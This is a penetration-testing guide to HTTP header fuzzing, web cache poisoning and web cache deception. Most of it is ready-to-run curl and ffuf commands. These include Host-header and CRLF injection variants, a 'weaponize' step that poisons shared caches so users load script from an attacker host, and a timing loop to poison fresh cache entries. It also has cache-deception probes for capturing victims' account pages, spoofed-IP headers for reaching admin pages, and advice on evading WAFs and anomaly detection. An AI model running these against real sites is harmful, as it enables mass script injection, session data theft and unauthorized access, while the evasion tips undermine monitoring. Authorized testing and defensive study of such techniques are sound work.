# Header and Cache Fuzzing

> **OWASP Mapping:** WSTG-INPV-15 — Testing for HTTP Splitting/Smuggling
> **OWASP Top 10:** A05:2021 Security Misconfiguration
> **CWE:** CWE-525 (Use of Web Browser Cache Containing Sensitive Information)
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

HTTP headers control routing, caching, authentication, and content negotiation across the web infrastructure stack. Many of these headers are processed by intermediary systems -- CDNs, reverse proxies, load balancers, WAFs -- that operate independently from the application server. When intermediaries and applications disagree on which headers matter, attackers can exploit the gap.

Web cache poisoning and web cache deception are high-impact vulnerabilities that arise from header processing inconsistencies. Cache poisoning injects malicious content into shared caches, affecting all users who receive the poisoned response. Cache deception tricks caches into storing sensitive per-user responses, allowing attackers to retrieve them. Both are discovered through systematic header fuzzing.

## Technical Deep-Dive

### Cache Key Fundamentals

A cache key is the set of request attributes that a cache uses to determine whether a cached response matches a new request. Understanding cache keys is essential for both cache poisoning and cache deception.

**Typical cache key components:**
- Host header
- URL path
- Query string (sometimes specific parameters only)
- Vary header values (commonly Accept-Encoding, Accept-Language)

**NOT typically in the cache key (unkeyed):**
- Most custom headers (X-Forwarded-Host, X-Original-URL)
- Cookies (except when Vary includes Cookie)
- Request body
- HTTP method (GET and HEAD often share keys)

**Identifying the cache key:**

```
# Send two requests with different header values
# If both return the same cached response, that header is unkeyed

# Request 1: baseline
GET /page HTTP/1.1
Host: target.com
X-Forwarded-Host: target.com

# Request 2: modified unkeyed header
GET /page HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# If Request 2 returns the same cached response as Request 1 but
# with reflected evil.com content, X-Forwarded-Host is unkeyed and
# its value is reflected -- cache poisoning is possible
```

### Discovering Unkeyed Headers with Param Miner

Param Miner's header mining mode systematically tests which headers influence the response without being part of the cache key.

**Workflow:**

1. In Burp, navigate to a cacheable page (look for Cache-Control, Age, X-Cache headers)
2. Right-click the request > Extensions > Param Miner > Guess headers
3. Param Miner adds a cache buster to each request to avoid interference
4. Review results in Burp's Issues panel

**Param Miner Configuration for Header Mining:**

```
Param Miner > Options:
  - Add dynamic cachebuster: MUST be enabled
  - Skip boring headers: Enable (reduces noise)
  - Max params per request: 3 (lower = fewer false positives)
  - Response diffing: Enable body and header checks
```

**Interpreting Results:**

Param Miner reports headers that caused response differences:
- **Body change**: header value is reflected in the response body (potential XSS via cache poisoning)
- **Header change**: header influences response headers (redirect poisoning, CORS manipulation)
- **Status code change**: header changes access control or routing

### Unkeyed Header Fuzzing Wordlist

Key headers to test for cache poisoning:

```
X-Forwarded-Host
X-Forwarded-Server
X-Original-URL
X-Rewrite-URL
X-Forwarded-Scheme
X-Forwarded-Proto
X-HTTP-Method-Override
X-Method-Override
X-Forwarded-Port
X-Host
X-Forwarded-For
Forwarded
X-Real-IP
X-Remote-Addr
X-Client-IP
X-Original-Host
X-Proxy-URL
X-ProxyUser-Ip
X-Wap-Profile
X-Cluster-Client-IP
True-Client-IP
CF-Connecting-IP
Fastly-Client-IP
X-Azure-ClientIP
X-Akamai-Config-Log-Detail
X-Backend
X-Custom-IP-Authorization
X-Originating-IP
Via
```

**Manual header fuzzing with ffuf:**

```bash
# Fuzz header names to find reflected/processed headers
ffuf -u "https://target.com/page" \
  -H "FUZZ: evil.com" \
  -w headers_wordlist.txt \
  -mc all -fc 404 \
  -fr "evil.com"  # match regex: show responses containing evil.com

# Fuzz X-Forwarded-Host values
ffuf -u "https://target.com/page" \
  -H "X-Forwarded-Host: FUZZ" \
  -w <(printf "evil.com\nattacker.com\n127.0.0.1\nlocalhost\n") \
  -mc all
```

### Host Header Fuzzing

The Host header receives special processing by both the application and infrastructure. Multiple bypass techniques exist:

```
# Standard
GET /page HTTP/1.1
Host: target.com

# Duplicate Host header
GET /page HTTP/1.1
Host: target.com
Host: evil.com

# Port injection
GET /page HTTP/1.1
Host: target.com:evil.com

# Absolute URL with different Host
GET https://target.com/page HTTP/1.1
Host: evil.com

# @-based injection
GET /page HTTP/1.1
Host: evil.com@target.com

# Space injection
GET /page HTTP/1.1
Host: target.com evil.com

# Tab injection
GET /page HTTP/1.1
Host: target.com\tevil.com

# Newline injection (CRLF)
GET /page HTTP/1.1
Host: target.com\r\nX-Injected: header

# Subdomain substitution
GET /page HTTP/1.1
Host: evil-target.com
```

### Cache Poisoning Exploitation Chain

**Step-by-step practical workflow:**

**Step 1: Identify cacheable responses**

```bash
# Look for caching indicators
curl -s -D - "https://target.com/page" | grep -iE "cache-control|age|x-cache|cf-cache|cdn-cache"

# Example indicators of caching:
# Cache-Control: public, max-age=3600
# Age: 120
# X-Cache: HIT
# CF-Cache-Status: HIT
```

**Step 2: Discover unkeyed inputs**

Use Param Miner or manual testing:

```bash
# Test if X-Forwarded-Host is reflected
curl -s "https://target.com/page" \
  -H "X-Forwarded-Host: test-reflection.com" \
  | grep "test-reflection.com"
```

**Step 3: Confirm unkeyed status**

```bash
# Send poisoned request, then check if subsequent normal requests serve poisoned content
# Request 1: poison the cache
curl -s "https://target.com/page?cachebuster=123" \
  -H "X-Forwarded-Host: evil.com"

# Request 2: normal request (should get cached poisoned response)
curl -s "https://target.com/page?cachebuster=123" \
  | grep "evil.com"
# If evil.com appears, the cache served the poisoned response
```

**Step 4: Weaponize the payload**

```bash
# If the X-Forwarded-Host is used in <script src="..."> or <link href="...">:
curl -s "https://target.com/page" \
  -H "X-Forwarded-Host: evil.com"
# Response contains: <script src="https://evil.com/js/app.js">
# Host evil.com/js/app.js with malicious JavaScript
# All subsequent users receive the poisoned page until cache expires
```

**Step 5: Time the attack**

```bash
# Wait for cache expiry (check Age header and max-age)
# When Age approaches max-age, the cache will refresh
# Send the poisoned request just as the cache expires to poison the fresh entry
while true; do
  age=$(curl -s -D - "https://target.com/page" | grep -i "^age:" | awk '{print $2}' | tr -d '\r')
  echo "Cache age: $age"
  if [ "$age" -lt 5 ] 2>/dev/null; then
    echo "Cache is fresh -- sending poison request"
    curl -s "https://target.com/page" -H "X-Forwarded-Host: evil.com" > /dev/null
    break
  fi
  sleep 5
done
```

### Web Cache Deception Fuzzing

Cache deception tricks the cache into storing a response that contains user-specific data by appending a cacheable extension to a dynamic URL.

**Path Confusion Techniques:**

```bash
# Extension appending -- cache sees .css (static), server sees /account
curl -s "https://target.com/account.css" -H "Cookie: session=VICTIM"
curl -s "https://target.com/account/anything.js" -H "Cookie: session=VICTIM"
curl -s "https://target.com/account%2f.css" -H "Cookie: session=VICTIM"

# Directory-style confusion
curl -s "https://target.com/account/x.css" -H "Cookie: session=VICTIM"
curl -s "https://target.com/account/..%2f..%2f.js" -H "Cookie: session=VICTIM"

# Null byte injection (older systems)
curl -s "https://target.com/account%00.css" -H "Cookie: session=VICTIM"

# Semicolon path parameter
curl -s "https://target.com/account;x.css" -H "Cookie: session=VICTIM"
```

**Systematic cache deception fuzzing:**

```bash
# Test multiple extensions against a sensitive page
for ext in css js png jpg gif svg ico woff woff2 ttf json xml; do
  echo -n "/account.$ext: "
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    "https://target.com/account.$ext" \
    -H "Cookie: session=VALID_SESSION"
  echo
done

# Test path variations
for path in \
  "/account.css" \
  "/account/x.css" \
  "/account/x.js" \
  "/account%2F.css" \
  "/account;.css" \
  "/account/.css"; do
  echo -n "$path: "
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    "https://target.com$path" \
    -H "Cookie: session=VALID_SESSION"
  echo
done
```

### Forwarded Header Fuzzing for Access Control Bypass

Some applications trust forwarded headers for access control decisions:

```bash
# Test common IP-based trust headers
for header in \
  "X-Forwarded-For: 127.0.0.1" \
  "X-Real-IP: 127.0.0.1" \
  "X-Originating-IP: 127.0.0.1" \
  "X-Client-IP: 127.0.0.1" \
  "True-Client-IP: 127.0.0.1" \
  "CF-Connecting-IP: 127.0.0.1" \
  "X-Forwarded-For: 10.0.0.1" \
  "X-Real-IP: 192.168.1.1" \
  "Forwarded: for=127.0.0.1"; do
  echo -n "$header -> "
  curl -s -o /dev/null -w "%{http_code}" \
    -H "$header" \
    "https://target.com/admin"
  echo
done
```

### Custom Internal Routing Header Discovery

Applications behind reverse proxies may process internal routing headers:

```bash
# Fuzz for internal routing headers
ffuf -u "https://target.com/api/endpoint" \
  -H "FUZZ: /admin/internal" \
  -w <(cat <<'HEADERS'
X-Original-URL
X-Rewrite-URL
X-Override-URL
X-Custom-URL
X-Backend-URL
X-Proxy-URL
X-Real-URL
X-Forwarded-Path
X-Forwarded-Prefix
HEADERS
) -mc all -fs 4242
```

**Burp Match-and-Replace for persistent header injection:**

```
Burp > Proxy > Options > Match and Replace:
  Type: Request header
  Match: [leave empty]
  Replace: X-Forwarded-Host: evil.com
  Comment: Cache poisoning testing

# This injects the header into every proxied request,
# making it easy to observe which responses are affected
```

### Tools

| Tool | Purpose | Usage |
|------|---------|-------|
| Param Miner | Discover unkeyed headers | Burp extension, "Guess headers" mode |
| ffuf | Header value/name fuzzing | `-H "FUZZ: value"` or `-H "Header: FUZZ"` |
| Web Cache Vulnerability Scanner | Automated cache poisoning testing | `wcvs -u https://target.com` |
| curl | Manual header testing and verification | Direct HTTP requests with custom headers |
| Burp Match-and-Replace | Persistent header injection | Proxy > Options > Match and Replace |

## Detection & Mitigation Awareness

**Detection Indicators:**
- Requests with unusual or non-standard HTTP headers
- Multiple requests to same URL with varying header combinations
- Cache poisoning attempts visible in CDN/proxy logs as header manipulation
- Sudden appearance of X-Forwarded-Host or X-Original-URL headers from external sources

**Evasion Considerations:**
- Use cache busters during discovery to avoid poisoning during testing
- Send poisoned requests at low volume to avoid triggering anomaly detection
- Use header values that look legitimate (real domain names, valid IP ranges)
- Some WAFs specifically monitor for X-Forwarded-Host manipulation -- test with less common headers first

## Cross-References

- [Header Injection](../06-injection-attacks/header-injection.md) -- HTTP header injection and response splitting attacks
- [SSRF](../08-server-side-attacks/ssrf.md) -- SSRF via forwarded headers
- [Parameter and Input Fuzzing](parameter-and-input-fuzzing.md) -- general parameter discovery including Param Miner
- [Fuzzing Fundamentals](fuzzing-fundamentals.md) -- overall fuzzing methodology

## References

- James Kettle, "Practical Web Cache Poisoning" (https://portswigger.net/research/practical-web-cache-poisoning)
- James Kettle, "Web Cache Entanglement" (https://portswigger.net/research/web-cache-entanglement)
- Omer Gil, "Web Cache Deception" (https://omergil.blogspot.com/2017/02/web-cache-deception-attack.html)
- Param Miner (https://github.com/PortSwigger/param-miner)
- Web Cache Vulnerability Scanner (https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner)
- OWASP Testing Guide: WSTG-INPV-15 (https://owasp.org/www-project-web-security-testing-guide/)
